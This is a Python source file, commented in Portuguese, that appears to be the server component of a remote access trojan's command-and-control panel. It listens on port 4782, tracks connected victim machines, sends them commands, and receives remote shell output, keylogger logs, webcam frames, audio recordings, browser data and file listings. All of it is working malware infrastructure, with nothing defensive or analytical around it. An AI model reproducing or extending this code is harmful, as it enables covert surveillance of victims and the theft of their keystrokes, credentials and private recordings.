import socket
import threading
import json
import base64
import pickle
from PyQt5.QtCore import QObject, pyqtSignal

class ServerNetwork(QObject):
    client_connected = pyqtSignal(str, dict)  # client_id, client_info
    client_disconnected = pyqtSignal(str)     # client_id
    message_received = pyqtSignal(str, str, object)  # client_id, type, data
    
    def __init__(self, host='0.0.0.0', port=4782):
        super().__init__()
        self.host = host
        self.port = port
        self.server_socket = None
        self.clients = {}
        self.running = False
        self.client_counter = 0
        
    def start(self):
        """Inicia o servidor"""
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(100)
            self.server_socket.settimeout(1)
            
            self.running = True
            threading.Thread(target=self.accept_clients, daemon=True).start()
            print(f"Server started on {self.host}:{self.port}")
            
        except Exception as e:
            print(f"Error starting server: {e}")
            
    def accept_clients(self):
        """Aceita conexões de clientes"""
        while self.running:
            try:
                client_socket, client_address = self.server_socket.accept()
                client_id = f"client_{self.client_counter}"
                self.client_counter += 1
                
                # Cria handler para o cliente
                client_handler = ClientHandler(
                    client_id, client_socket, client_address, self
                )
                self.clients[client_id] = client_handler
                
                threading.Thread(
                    target=client_handler.handle,
                    daemon=True
                ).start()
                
            except socket.timeout:
                continue
            except Exception as e:
                if self.running:
                    print(f"Error accepting client: {e}")
                    
    def send_command(self, client_id, command):
        """Envia comando para cliente específico"""
        if client_id in self.clients:
            self.clients[client_id].send_command(command)
            
    def broadcast(self, command):
        """Envia comando para todos os clientes"""
        for client_id in self.clients:
            self.send_command(client_id, command)
            
    def remove_client(self, client_id):
        """Remove cliente"""
        if client_id in self.clients:
            del self.clients[client_id]
            self.client_disconnected.emit(client_id)
            
    def stop(self):
        """Para o servidor"""
        self.running = False
        
        # Desconecta todos os clientes
        for client_id in list(self.clients.keys()):
            self.clients[client_id].disconnect()
            
        if self.server_socket:
            self.server_socket.close()

class ClientHandler:
    def __init__(self, client_id, socket, address, server):
        self.client_id = client_id
        self.socket = socket
        self.address = address
        self.server = server
        self.running = True
        self.client_info = {}
        
    def handle(self):
        """Lida com a comunicação do cliente"""
        try:
            # Recebe informações iniciais
            initial_data = self.receive()
            if initial_data:
                self.client_info = json.loads(initial_data)
                self.client_info['ip'] = self.address[0]
                self.client_info['status'] = 'active'
                
                # Emite sinal de cliente conectado
                self.server.client_connected.emit(self.client_id, self.client_info)
                
                # Loop principal de comunicação
                while self.running:
                    try:
                        data = self.receive()
                        if not data:
                            break
                            
                        self.process_message(data)
                        
                    except Exception as e:
                        print(f"Error handling client {self.client_id}: {e}")
                        break
                        
        except Exception as e:
            print(f"Error in client handler {self.client_id}: {e}")
            
        finally:
            self.disconnect()
            
    def receive(self, buffer_size=65536):
        """Recebe dados do cliente"""
        try:
            # Primeiro recebe o tamanho dos dados
            size_data = self.socket.recv(8)
            if not size_data:
                return None
                
            data_size = int.from_bytes(size_data, 'big')
            
            # Recebe os dados reais
            received_data = b''
            while len(received_data) < data_size:
                chunk = self.socket.recv(min(buffer_size, data_size - len(received_data)))
                if not chunk:
                    return None
                received_data += chunk
                
            return received_data.decode('utf-8')
            
        except Exception as e:
            print(f"Error receiving data: {e}")
            return None
            
    def send(self, data):
        """Envia dados para o cliente"""
        try:
            if isinstance(data, str):
                data = data.encode('utf-8')
                
            # Primeiro envia o tamanho
            data_size = len(data)
            self.socket.send(data_size.to_bytes(8, 'big'))
            
            # Depois envia os dados
            self.socket.send(data)
            
        except Exception as e:
            print(f"Error sending data: {e}")
            self.disconnect()
            
    def send_command(self, command):
        """Envia comando para o cliente"""
        message = {
            'type': 'command',
            'data': command
        }
        self.send(json.dumps(message))
        
    def process_message(self, data):
        """Processa mensagem recebida"""
        try:
            message = json.loads(data)
            msg_type = message.get('type')
            msg_data = message.get('data')
            
            if msg_type == 'response':
                # Processa resposta de comando
                self.server.message_received.emit(
                    self.client_id, 'response', msg_data
                )
                
            elif msg_type == 'file_list':
                # Processa lista de arquivos
                self.server.message_received.emit(
                    self.client_id, 'file_list', msg_data
                )
                
            elif msg_type == 'shell_output':
                # Processa saída do shell
                self.server.message_received.emit(
                    self.client_id, 'shell_output', msg_data
                )
                
            elif msg_type == 'keylogger_logs':
                # Processa logs do keylogger
                self.server.message_received.emit(
                    self.client_id, 'keylogger_logs', msg_data
                )
                
            elif msg_type == 'webcam_frame':
                # Processa frame da webcam
                frame_data = base64.b64decode(msg_data)
                self.server.message_received.emit(
                    self.client_id, 'webcam_frame', frame_data
                )
                
            elif msg_type == 'browser_data':
                # Processa dados do navegador
                self.server.message_received.emit(
                    self.client_id, 'browser_data', msg_data
                )
                
            elif msg_type == 'audio_data':
                # Processa dados de áudio
                audio_data = base64.b64decode(msg_data)
                self.server.message_received.emit(
                    self.client_id, 'audio_data', audio_data
                )
                
            elif msg_type == 'client_update':
                # Atualiza informações do cliente
                self.client_info.update(msg_data)
                self.server.message_received.emit(
                    self.client_id, 'client_info', self.client_info
                )
                
        except Exception as e:
            print(f"Error processing message: {e}")
            
    def disconnect(self):
        """Desconecta o cliente"""
        self.running = False
        try:
            self.socket.close()
        except:
            pass
            
        self.server.remove_client(self.client_id)